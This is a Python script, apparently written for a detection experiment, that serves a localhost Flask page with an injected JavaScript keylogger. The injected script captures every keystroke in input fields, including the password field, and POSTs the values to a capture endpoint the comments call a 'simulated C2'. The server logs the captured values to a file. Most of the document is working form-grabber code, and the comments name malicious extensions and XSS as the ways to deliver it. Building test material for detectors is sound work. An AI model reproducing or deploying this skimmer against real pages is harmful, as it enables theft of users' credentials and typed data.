#!/usr/bin/env python3
"""
browser_keylogger_demo.py — BROWSER-BASED keylogger implementation (educational).

One of the three implementation classes the committee asked for ("browser-based").
Browser keyloggers live inside a malicious extension / injected script and capture
form inputs on the page (login fields, search boxes, etc.).

This is a *simulation* for your detection experiment: it runs a tiny local Flask app
that includes a "malicious" page-script (inject_keylogger.js) which captures every
keystroke in the form fields and POSTs them to an endpoint that logs them.

It runs ONLY on your own machine (localhost). It proves the browser-based technique
so you can test whether your network/behavioral detectors catch it.

REQUIRES:
    pip install flask

USAGE:
    python browser_keylogger_demo.py
    -> open http://127.0.0.1:5050 in your own browser
    -> type into the "Username / Password" fields
    -> watch keystrokes appear in the console / captured_inputs.log
"""

import json
import os
from datetime import datetime
from pathlib import Path

# The "malicious" payload injected into the page. In the real world this would be
# delivered via a malicious browser extension or XSS. Here it just logs to our
# endpoint. Captures form inputs on the page.
INJECTED_SCRIPT = r"""
<script>
  (function(){
    var CAPTURE_URL = "http://127.0.0.1:5050/capture";
    // capture keystrokes in any input/textarea on the page
    document.addEventListener('input', function(ev){
      if (ev.target && (ev.target.tagName === 'INPUT' || ev.target.tagName === 'TEXTAREA')) {
        var payload = {field: ev.target.name || ev.target.id,
                       value: ev.target.value,
                       ts: Date.now()};
        // fire-and-forget exfiltration to our log endpoint (simulated C2)
        try {
          fetch(CAPTURE_URL, {method:'POST', body: JSON.stringify(payload),
                              headers:{'Content-Type':'application/json'}});
        } catch(e){}
      }
    }, true);
  })();
</script>
"""

LOG_FILE = Path("captured_inputs.log")


def make_app():
    from flask import Flask, request, Response

    app = Flask(__name__)

    @app.route("/")
    def index():
        return f"""<html><body>
          <h2>Educational Browser-Keylogger Demo (localhost only)</h2>
          <p>Type into the fields below. Keystrokes are captured and POSTed to
             /capture, exactly like a browser-based keylogger would.</p>
          <form>
            <label>Username: <input name="username" autocomplete="off"></label><br>
            <label>Password: <input name="password" type="password" autocomplete="off"></label><br>
          </form>
          {INJECTED_SCRIPT}
          <p><i>Log written to {LOG_FILE}</i></p>
        </body></html>"""

    @app.route("/capture", methods=["POST"])
    def capture():
        try:
            data = json.loads(request.data.decode("utf-8"))
        except Exception:
            data = {"raw": request.data.decode("utf-8", "ignore")}
        line = f"[{datetime.now().isoformat(timespec='seconds')}] " \
               f"field={data.get('field','?')} value={data.get('value','')}\n"
        with open(LOG_FILE, "a", encoding="utf-8") as fh:
            fh.write(line)
        print("  [captured] " + line.strip())
        return Response("ok", status=200)

    return app


if __name__ == "__main__":
    print("=" * 60)
    print("  BROWSER-BASED KEYLOGGER DEMO (localhost only, your own machine)")
    print("=" * 60)
    print("  Open http://127.0.0.1:5050 in your own browser and type.")
    print(f"  Captured inputs -> {LOG_FILE}")
    print("  Press Ctrl+C to stop.\n")
    app = make_app()
    app.run(host="127.0.0.1", port=5050, debug=False)
